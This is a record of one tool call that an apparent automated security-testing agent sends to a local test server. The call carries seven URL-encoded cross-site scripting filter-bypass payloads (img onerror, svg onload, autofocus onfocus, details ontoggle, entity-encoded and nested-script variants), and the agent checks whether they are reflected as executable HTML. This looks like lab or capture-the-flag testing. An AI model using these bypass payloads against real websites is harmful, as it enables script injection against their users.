# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s，7个绕过payload全部返回200，检查响应体中payload是否以可执行HTML形式存在","directly_call_identifier":"bypass_payload_probes_7","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32836","concurrent":4,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%26%2397%3B%26%23108%3B%26%23101%3B%26%23114%3B%26%23116%3B%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B\n/page?name=%22%3E%3Csvg%20onload%3Dalert%60XSS%60%3E\n/page?name=%22%3E%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10}}
```

